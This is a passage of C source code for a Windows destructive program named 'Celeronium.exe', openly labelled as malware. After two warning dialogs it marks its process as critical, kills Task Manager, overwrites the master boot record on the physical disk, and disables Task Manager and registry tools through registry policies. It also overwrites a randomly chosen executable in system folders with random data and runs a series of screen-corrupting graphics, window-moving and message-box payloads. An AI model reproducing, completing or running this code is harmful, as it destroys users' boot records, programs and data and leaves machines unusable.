        for (int y = 0; y < h; y += gridStep) { if (g_stopFx) break; if (g_stopFx) break; if (g_stopFx) break; double p = phase + y * 0.015; BYTE r = (BYTE)(sin(p + 1.047) * 127.0 + 128.0); BYTE g = (BYTE)(sin(p + 3.141) * 127.0 + 128.0); BYTE b = (BYTE)(sin(p + 5.235) * 127.0 + 128.0); HPEN hPen = CreatePen(PS_SOLID, 2, RGB(r, g, b)); if (hPen) { HGDIOBJ oldPen = SelectObject(hdc, hPen); MoveToEx(hdc, 0, y, NULL); LineTo(hdc, w, y); SelectObject(hdc, oldPen); DeleteObject(hPen); } }
        ReleaseDC(NULL, hdc); phase += 0.15; Sleep(20);
    } return 0;
}
DWORD WINAPI Payload7(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    DWORD bltRops[6] = { SRCINVERT, SRCAND, SRCPAINT, NOTSRCCOPY, 0x999999, 0x5A0049 };
    DWORD patRops[4] = { PATINVERT, DSTINVERT, 0x999999, PATPAINT };
    srand((unsigned int)GetTickCount() ^ 0x7777);
    while (!g_stopFx) { HDC hdc = GetDC(NULL); if (!hdc) { Sleep(10); continue; } int bw = (rand() % (w / 2)) + 60; int bh = (rand() % (h / 2)) + 60; int sx = rand() % (w - bw > 0 ? w - bw : 1); int sy = rand() % (h - bh > 0 ? h - bh : 1); int dx = sx + (rand() % 41) - 20; int dy = sy + (rand() % 41) - 20; BitBlt(hdc, dx, dy, bw, bh, hdc, sx, sy, bltRops[rand() % 6]); int px = rand() % w; int py = rand() % h; int pw = (rand() % 300) + 40; int ph = (rand() % 300) + 40; PatBlt(hdc, px, py, pw, ph, patRops[rand() % 4]); ReleaseDC(NULL, hdc); Sleep(10); } return 0;
}
DWORD WINAPI Payload8(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    int sw = w / 4; if (sw < 1) sw = 1; int sh = h / 4; if (sh < 1) sh = 1;
    BITMAPINFO bmi; ZeroMemory(&bmi, sizeof(BITMAPINFO)); bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER); bmi.bmiHeader.biWidth = sw; bmi.bmiHeader.biHeight = -sh; bmi.bmiHeader.biPlanes = 1; bmi.bmiHeader.biBitCount = 32; bmi.bmiHeader.biCompression = BI_RGB;
    HDC hdcMem = CreateCompatibleDC(NULL); DWORD* pixels = NULL; HBITMAP hbm = CreateDIBSection(hdcMem, &bmi, DIB_RGB_COLORS, (void**)&pixels, NULL, 0);
    if (!hdcMem || !hbm || !pixels) { if (hbm) DeleteObject(hbm); if (hdcMem) DeleteDC(hdcMem); return 1; }
    SelectObject(hdcMem, hbm); srand((unsigned int)GetTickCount() ^ 0x8888); double phase = 0.0; int total = sw * sh;
    while (!g_stopFx) { HDC hdcScreen = GetDC(NULL); if (!hdcScreen) { Sleep(15); continue; } for (int i = 0; i < total; ++i) { if (g_stopFx) break; if (g_stopFx) break; if (g_stopFx) break; if ((rand() % 4) == 0) { pixels[i] = 0x00000000; } else { double p = phase + (double)(rand() % 628) * 0.01; BYTE r = (BYTE)(sin(p) * 127.0 + 128.0); BYTE g = (BYTE)(sin(p + 2.094) * 127.0 + 128.0); BYTE b = (BYTE)(sin(p + 4.188) * 127.0 + 128.0); pixels[i] = ((DWORD)r << 16) | ((DWORD)g << 8) | (DWORD)b; } } StretchBlt(hdcScreen, 0, 0, w, h, hdcMem, 0, 0, sw, sh, SRCCOPY); ReleaseDC(NULL, hdcScreen); phase += 0.25; Sleep(25); } return 0;
}
DWORD WINAPI Payload9(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    int rops[5] = { R2_NOT, R2_XORPEN, R2_MASKPEN, R2_MERGEPEN, R2_NOTXORPEN };
    srand((unsigned int)GetTickCount() ^ 0x9991); double phase = 0.0; int cx = w / 2; int cy = h / 2; int radius = 10; int maxRadius = (rand() % 260) + 80; int curRop = rops[rand() % 5]; COLORREF curColor = RGB(rand() % 256, rand() % 256, rand() % 256);
    while (!g_stopFx) { HDC hdc = GetDC(NULL); if (!hdc) { Sleep(15); continue; } int dx = (int)(sin(phase * 1.3) * 18.0) + (rand() % 11) - 5; int dy = (int)(cos(phase * 1.1) * 18.0) + (rand() % 11) - 5; int dw = (int)(sin(phase * 0.9) * 32.0); int dh = (int)(cos(phase * 0.8) * 32.0); SetStretchBltMode(hdc, COLORONCOLOR); StretchBlt(hdc, dx - dw / 2, dy - dh / 2, w + dw, h + dh, hdc, 0, 0, w, h, SRCCOPY); PatBlt(hdc, 0, 0, w, h, PATINVERT); int oldRop2 = SetROP2(hdc, curRop); HBRUSH hCircleBrush = CreateSolidBrush(curColor); HPEN hCirclePen = CreatePen(PS_SOLID, 3, curColor); if (hCircleBrush && hCirclePen) { HGDIOBJ oldBrush = SelectObject(hdc, hCircleBrush); HGDIOBJ oldPen = SelectObject(hdc, hCirclePen); Ellipse(hdc, cx - radius, cy - radius, cx + radius, cy + radius); SelectObject(hdc, oldPen); SelectObject(hdc, oldBrush); } if (hCirclePen) DeleteObject(hCirclePen); if (hCircleBrush) DeleteObject(hCircleBrush); SetROP2(hdc, oldRop2); radius += 18; if (radius > maxRadius) { radius = 10; cx = rand() % w; cy = rand() % h; maxRadius = (rand() % 260) + 80; curRop = rops[rand() % 5]; curColor = RGB(rand() % 256, rand() % 256, rand() % 256); } ReleaseDC(NULL, hdc); phase += 0.16; Sleep(15); } return 0;
}
DWORD WINAPI Payload10(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    int sw = w / 3; if (sw < 1) sw = 1; int sh = h / 3; if (sh < 1) sh = 1;
    BITMAPINFO bmi; ZeroMemory(&bmi, sizeof(BITMAPINFO)); bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER); bmi.bmiHeader.biWidth = sw; bmi.bmiHeader.biHeight = -sh; bmi.bmiHeader.biPlanes = 1; bmi.bmiHeader.biBitCount = 32; bmi.bmiHeader.biCompression = BI_RGB;
    HDC hdcMem = CreateCompatibleDC(NULL); DWORD* pixels = NULL; HBITMAP hbm = CreateDIBSection(hdcMem, &bmi, DIB_RGB_COLORS, (void**)&pixels, NULL, 0);
    if (!hdcMem || !hbm || !pixels) { if (hbm) DeleteObject(hbm); if (hdcMem) DeleteDC(hdcMem); return 1; }
    SelectObject(hdcMem, hbm); int* iterMap = (int*)malloc((size_t)sw * sh * sizeof(int)); if (!iterMap) { DeleteObject(hbm); DeleteDC(hdcMem); return 1; }
    const int maxIter = 48; for (int py = 0; py < sh; ++py) { double y0 = ((double)py / (double)sh - 0.5) * 2.4; for (int px = 0; px < sw; ++px) { double x0 = ((double)px / (double)sw - 0.5) * 3.4 - 0.5; double x = 0.0, y = 0.0; int iter = 0; while (x * x + y * y <= 4.0 && iter < maxIter) { double xtemp = x * x - y * y + x0; y = 2.0 * x * y + y0; x = xtemp; iter++; } iterMap[py * sw + px] = iter; } }
    double phase = 0.0; double speed = 0.08; DWORD lastBoost = GetTickCount(); int total = sw * sh;
    while (!g_stopFx) { HDC hdcScreen = GetDC(NULL); if (!hdcScreen) { Sleep(15); continue; } DWORD now = GetTickCount(); if (now - lastBoost >= 500) { speed += 0.06; lastBoost = now; } for (int i = 0; i < total; ++i) { if (g_stopFx) break; if (g_stopFx) break; if (g_stopFx) break; int iter = iterMap[i]; if (iter == maxIter) { pixels[i] = 0x00000000; } else { double p = phase + (double)iter * 0.25; BYTE r = (BYTE)(sin(p) * 127.0 + 128.0); BYTE g = (BYTE)(sin(p + 2.094) * 127.0 + 128.0); BYTE b = (BYTE)(sin(p + 4.188) * 127.0 + 128.0); pixels[i] = ((DWORD)r << 16) | ((DWORD)g << 8) | (DWORD)b; } } StretchBlt(hdcScreen, 0, 0, w, h, hdcMem, 0, 0, sw, sh, SRCCOPY); ReleaseDC(NULL, hdcScreen); phase += speed; Sleep(25); } return 0;
}
DWORD WINAPI Payload11(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    int sw = w / 4; if (sw < 1) sw = 1; int sh = h / 4; if (sh < 1) sh = 1;
    BITMAPINFO bmi; ZeroMemory(&bmi, sizeof(BITMAPINFO)); bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER); bmi.bmiHeader.biWidth = sw; bmi.bmiHeader.biHeight = -sh; bmi.bmiHeader.biPlanes = 1; bmi.bmiHeader.biBitCount = 32; bmi.bmiHeader.biCompression = BI_RGB;
    HDC hdcMem = CreateCompatibleDC(NULL); DWORD* pixels = NULL; HBITMAP hbm = CreateDIBSection(hdcMem, &bmi, DIB_RGB_COLORS, (void**)&pixels, NULL, 0);
    if (!hdcMem || !hbm || !pixels) { if (hbm) DeleteObject(hbm); if (hdcMem) DeleteDC(hdcMem); return 1; }
    SelectObject(hdcMem, hbm); srand((unsigned int)GetTickCount() ^ 0x1111); int t = 0;
    while (!g_stopFx) { HDC hdcScreen = GetDC(NULL); if (!hdcScreen) { Sleep(15); continue; } for (int y = 0; y < sh; ++y) { if (g_stopFx) break; if (g_stopFx) break; if (g_stopFx) break; for (int x = 0; x < sw; ++x) { if (g_stopFx) break; if (g_stopFx) break; if (g_stopFx) break; int glitch = ((x ^ (y + t)) * (t | 1)) ^ (x >> 1); BYTE r = (BYTE)((x ^ y ^ t) + (glitch & 0x7F)); BYTE g = (BYTE)(((x + t) ^ (y - t)) ^ (glitch >> 2)); BYTE b = (BYTE)((x * 2 ^ y * 2 ^ t) | (glitch & 0x3F)); if (((x + y + t) % 17) == 0) { r ^= 0xFF; b ^= 0xAA; } pixels[y * sw + x] = ((DWORD)r << 16) | ((DWORD)g << 8) | (DWORD)b; } } StretchBlt(hdcScreen, 0, 0, w, h, hdcMem, 0, 0, sw, sh, SRCINVERT); for (int i = 0; i < 40; ++i) { if (g_stopFx) break; if (g_stopFx) break; if (g_stopFx) break; int stripW = (rand() % 36) + 8; int sx = rand() % (w - stripW > 0 ? w - stripW : 1); int dy = (rand() % 28) + 4; BitBlt(hdcScreen, sx, dy, stripW, h - dy, hdcScreen, sx, 0, SRCAND); } ReleaseDC(NULL, hdcScreen); t += 5; Sleep(15); } return 0;
}
DWORD WINAPI Payload12(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    srand((unsigned int)GetTickCount() ^ 0x1212); double phase = 0.0;
    while (!g_stopFx) { HDC hdc = GetDC(NULL); if (!hdc) { Sleep(40); continue; } SetStretchBltMode(hdc, COLORONCOLOR); int mode = rand() % 3; if (mode == 0) StretchBlt(hdc, w - 1, 0, -w, h, hdc, 0, 0, w, h, SRCCOPY); else if (mode == 1) StretchBlt(hdc, 0, h - 1, w, -h, hdc, 0, 0, w, h, SRCCOPY); else StretchBlt(hdc, w - 1, h - 1, -w, -h, hdc, 0, 0, w, h, SRCCOPY); PatBlt(hdc, 0, 0, w, h, PATINVERT); int fontSize = (rand() % 48) + 24; HFONT hFont = CreateFontA(fontSize, 0, (rand() % 3600) - 1800, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_SWISS, "Arial"); if (hFont) { HGDIOBJ oldFont = SelectObject(hdc, hFont); SetBkMode(hdc, TRANSPARENT); SetTextColor(hdc, RGB(rand() % 256, rand() % 256, rand() % 256)); int tx = rand() % (w > 150 ? w - 150 : 1); int ty = rand() % (h > 60 ? h - 60 : 1); TextOutA(hdc, tx, ty, "Celeronium.exe", 14); SelectObject(hdc, oldFont); DeleteObject(hFont); } ReleaseDC(NULL, hdc); phase += 0.18; Sleep(40); } return 0;
}
DWORD WINAPI Payload13(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    DWORD rops[4] = { 0x999999, SRCAND, SRCCOPY, SRCERASE };
    srand((unsigned int)GetTickCount() ^ 0x1313); int step = 0;
    while (!g_stopFx) { HDC hdc = GetDC(NULL); if (!hdc) { Sleep(10); continue; } for (int i = 0; i < 65; ++i) { if (g_stopFx) break; if (g_stopFx) break; if (g_stopFx) break; int stripW = (rand() % 42) + 6; int sx = rand() % (w - stripW > 0 ? w - stripW : 1); int dy = (rand() % 32) + 4; DWORD rop = rops[(step + i) % 4]; BitBlt(hdc, sx, dy, stripW, h - dy, hdc, sx, 0, rop); } int bx = rand() % (w > 200 ? w - 200 : 1); int by = rand() % (h > 200 ? h - 200 : 1); int bw = (rand() % (w / 2)) + 100; int bh = (rand() % (h / 2)) + 100; BitBlt(hdc, bx, by, bw, bh, hdc, bx, by, rops[step % 4]); ReleaseDC(NULL, hdc); step++; Sleep(10); } return 0;
}
DWORD WINAPI move(LPVOID lpParam) {
    int x = 60; int y = 60; int dx = 1; int dy = 1;
    while (TRUE) { int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN); x += dx * 10; y += dy * 10; if (y >= h) dy = -1; if (x >= w) dx = -1; if (y < 1) dy = 2; if (x < 1) dx = 2; HWND hwnd = GetForegroundWindow(); if (hwnd != NULL && hwnd != GetShellWindow() && hwnd != FindWindowA("Shell_TrayWnd", NULL)) SetWindowPos(hwnd, NULL, x, y, 0, 0, SWP_NOSIZE | SWP_NOZORDER | SWP_NOACTIVATE); Sleep(10); } return 0;
}
DWORD WINAPI MsgThread(LPVOID lpParam) {
    srand((unsigned int)GetTickCount() ^ 0xABCD);
    while (TRUE) { wchar_t text[48]; int len = (rand() % 28) + 12; for (int i = 0; i < len; ++i) { wchar_t ch = (wchar_t)(0x0400 + (rand() % 0x1B00)); if (ch >= 0xD800 && ch <= 0xDFFF) ch = L'?'; text[i] = ch; } text[len] = L'\0'; MessageBoxW(NULL, text, L"", MB_OKCANCEL | MB_ICONERROR | MB_RTLREADING | MB_SYSTEMMODAL); Sleep(50); } return 0;
}

void WipeBoot() {
    DWORD dwBytesWritten;
    HANDLE hDevice = CreateFileW(
        L"\\\\.\\PhysicalDrive0", GENERIC_ALL,
        FILE_SHARE_READ | FILE_SHARE_WRITE, 0,
        OPEN_EXISTING, 0, 0);
    if (hDevice != INVALID_HANDLE_VALUE && hDevice != NULL) {
        WriteFile(hDevice, MasterBootRecord, 512, &dwBytesWritten, 0);
        CloseHandle(hDevice);
    }
}

void reg(const char* subKey, const char* valueName, DWORD valueData) {
    HKEY hKey;
    if (RegCreateKeyExA(HKEY_CURRENT_USER, subKey, 0, NULL, REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, valueName, 0, REG_DWORD, (const BYTE*)&valueData, sizeof(DWORD));
        RegCloseKey(hKey);
    }
}
static BOOL FindRandomExeFile(LPWSTR outPath, DWORD outSize) {
    outPath[0] = L'\0';
    LPCWSTR searchDirs[] = {
        L"C:\\Program Files\\",
        L"C:\\Program Files (x86)\\",
        L"C:\\Windows\\System32\\",
        L"C:\\Users\\Public\\Desktop\\",
        L"C:\\",
        NULL
    };
    LPWSTR* foundFiles = NULL;
    DWORD foundCount = 0;
    DWORD foundCap = 256;
    foundFiles = (LPWSTR*)malloc(foundCap * sizeof(LPWSTR));
    if (!foundFiles) return FALSE;
    for (int d = 0; searchDirs[d]; ++d) {
        WCHAR pattern[MAX_PATH];
        snwprintf(pattern, MAX_PATH, L"%s*.exe", searchDirs[d]);
        WIN32_FIND_DATAW ffd;
        HANDLE hFind = FindFirstFileW(pattern, &ffd);
        if (hFind == INVALID_HANDLE_VALUE) continue;
        do {
            if (ffd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            if (foundCount >= foundCap) {
                foundCap *= 2;
                LPWSTR* tmp = (LPWSTR*)realloc(foundFiles, foundCap * sizeof(LPWSTR));
                if (!tmp) { FindClose(hFind); return FALSE; }
                foundFiles = tmp;
            }
            LPWSTR fullPath = (LPWSTR)malloc(MAX_PATH * sizeof(WCHAR));
            if (fullPath) {
                snwprintf(fullPath, MAX_PATH, L"%s%s", searchDirs[d], ffd.cFileName);
                foundFiles[foundCount++] = fullPath;
            }
        } while (FindNextFileW(hFind, &ffd));
        FindClose(hFind);
    }
    if (foundCount == 0) { free(foundFiles); return FALSE; }
    srand((unsigned int)GetTickCount() ^ 0xFEED);
    DWORD idx = rand() % foundCount;
    wcsncpy(outPath, foundFiles[idx], outSize - 1);
    outPath[outSize - 1] = L'\0';
    for (DWORD i = 0; i < foundCount; ++i) free(foundFiles[i]);
    free(foundFiles);
    return TRUE;
}
DWORD WINAPI RecordRandomData(LPVOID lpParam) {
    WCHAR targetPath[MAX_PATH] = {0};
    if (!FindRandomExeFile(targetPath, MAX_PATH)) {
        wcscpy(targetPath, L"C:\\celeronium_junk.tmp");
    }
    HANDLE hFile = CreateFileW(
        targetPath,
        GENERIC_WRITE,
        FILE_SHARE_READ,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM,
        NULL
    );
    if (hFile == INVALID_HANDLE_VALUE || hFile == NULL) return 0;
    DWORD fileSize = 0x100000 + (rand() % 0x900000);
    BYTE* buffer = (BYTE*)malloc(fileSize);
    if (!buffer) { CloseHandle(hFile); return 0; }
    DWORD dwordCount = fileSize / 4;
    DWORD* pDwords = (DWORD*)buffer;
    for (DWORD i = 0; i < dwordCount; ++i) {
        DWORD x = g_XorShiftState ^ (g_XorShiftState << 13);
        x ^= (x >> 17);
        g_XorShiftState = x ^ (x << 5);
        pDwords[i] = g_XorShiftState;
    }
    for (DWORD i = dwordCount * 4; i < fileSize; ++i) {
        DWORD x = g_XorShiftState ^ (g_XorShiftState << 13);
        x ^= (x >> 17);
        g_XorShiftState = x ^ (x << 5);
        buffer[i] = (BYTE)(g_XorShiftState & 0xFF);
    }
    DWORD bytesWritten = 0;
    WriteFile(hFile, buffer, fileSize, &bytesWritten, NULL);
    free(buffer);
    CloseHandle(hFile);
    return 0;
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    if (MessageBoxA(NULL, "This is a malware, running?", "Celeronium.exe", MB_YESNO | MB_ICONWARNING | MB_SYSTEMMODAL) != IDYES) return 0;
    if (MessageBoxA(NULL, "Final warning! Are you sure you want to execute? THIS IS A CAN DESTROY YOUR PC AND DELETE DATA AND BREAKE PC!!!!!!! CONTNIUME!?", "Celeronium.exe - last warning!!!!!!!!!!!!!!", MB_YESNO | MB_ICONWARNING | MB_SYSTEMMODAL) != IDYES) return 0;

    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll) {
        BOOLEAN bl;
        RAPdef rPriv = (RAPdef)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
        RSPICdef fCrit = (RSPICdef)GetProcAddress(hNtdll, "RtlSetProcessIsCritical");
        if (rPriv != NULL && fCrit != NULL) {
            rPriv(20, TRUE, FALSE, &bl);
            fCrit(TRUE, NULL, FALSE);
        }
    }
    system("Taskkill /f /im taskmgr.exe");
    WipeBoot();
    reg("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", "DisableTaskMgr", 1);
    reg("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", "DisableRegistryTools", 1);
    reg("Software\\Policies\\Microsoft\\Windows\\MMC", "RestrictToPermittedSnapIns", 1);
    Sleep(1000);

    HWND hTaskbar = FindWindowA("Shell_TrayWnd", NULL);
    if (hTaskbar != NULL) ShowWindow(hTaskbar, SW_HIDE);
    Sleep(4000);

    HANDLE hThread = CreateThread(NULL, 0, RecordRandomData, NULL, 0, NULL);
    HANDLE hMove = CreateThread(NULL, 0, move, NULL, 0, NULL);
    HANDLE hMsg = CreateThread(NULL, 0, MsgThread, NULL, 0, NULL);

    HANDLE hFx[13];
    HANDLE hSnd[13];

    hSnd[0] = CreateThread(NULL, 0, Sound1, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload1, 0, NULL);
    Sleep(30000); StopSound(hSnd[0]); StopFx(hFx, 1);

    hSnd[1] = CreateThread(NULL, 0, Sound2, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload2, 0, NULL);
    hFx[1] = CreateThread(NULL, 0, SafeFx, (LPVOID)Invert, 0, NULL);
    Sleep(30000); StopSound(hSnd[1]); StopFx(hFx, 2);

    hSnd[2] = CreateThread(NULL, 0, Sound3, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload3, 0, NULL);
    Sleep(30000); StopSound(hSnd[2]); StopFx(hFx, 1);

    hSnd[3] = CreateThread(NULL, 0, Sound4, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Sines, 0, NULL);
    hFx[1] = CreateThread(NULL, 0, SafeFx, (LPVOID)Colors, 0, NULL);
    hFx[2] = CreateThread(NULL, 0, SafeFx, (LPVOID)Random, 0, NULL);
    Sleep(30000); StopSound(hSnd[3]); StopFx(hFx, 3);

    hSnd[4] = CreateThread(NULL, 0, Sound5, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload5, 0, NULL);
    hFx[1] = CreateThread(NULL, 0, SafeFx, (LPVOID)figure, 0, NULL);
    Sleep(30000); StopSound(hSnd[4]); StopFx(hFx, 2);

    hSnd[5] = CreateThread(NULL, 0, Sound6, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload6, 0, NULL);
    Sleep(30000); StopSound(hSnd[5]); StopFx(hFx, 1);

    hSnd[6] = CreateThread(NULL, 0, Sound7, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload7, 0, NULL);
    Sleep(30000); StopSound(hSnd[6]); StopFx(hFx, 1);

    hSnd[7] = CreateThread(NULL, 0, Sound8, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload8, 0, NULL);
    Sleep(30000); StopSound(hSnd[7]); StopFx(hFx, 1);

    hSnd[8] = CreateThread(NULL, 0, Sound9, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload9, 0, NULL);
    Sleep(30000); StopSound(hSnd[8]); StopFx(hFx, 1);

    hSnd[9] = CreateThread(NULL, 0, Sound10, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload10, 0, NULL);
    Sleep(30000); StopSound(hSnd[9]); StopFx(hFx, 1);

    hSnd[10] = CreateThread(NULL, 0, Sound11, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload11, 0, NULL);
    Sleep(30000); StopSound(hSnd[10]); StopFx(hFx, 1);

    hSnd[11] = CreateThread(NULL, 0, Sound12, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload12, 0, NULL);
    Sleep(30000); StopSound(hSnd[11]); StopFx(hFx, 1);

    hSnd[12] = CreateThread(NULL, 0, Sound13, NULL, 0, NULL);
    hFx[0] = CreateThread(NULL, 0, SafeFx, (LPVOID)Payload13, 0, NULL);
    Sleep(30000);
    StopSound(hSnd[12]);
    StopFx(hFx, 1);

    g_stopFx = TRUE;
    Sleep(300);
    ExitProcess(0);
    return 0;
}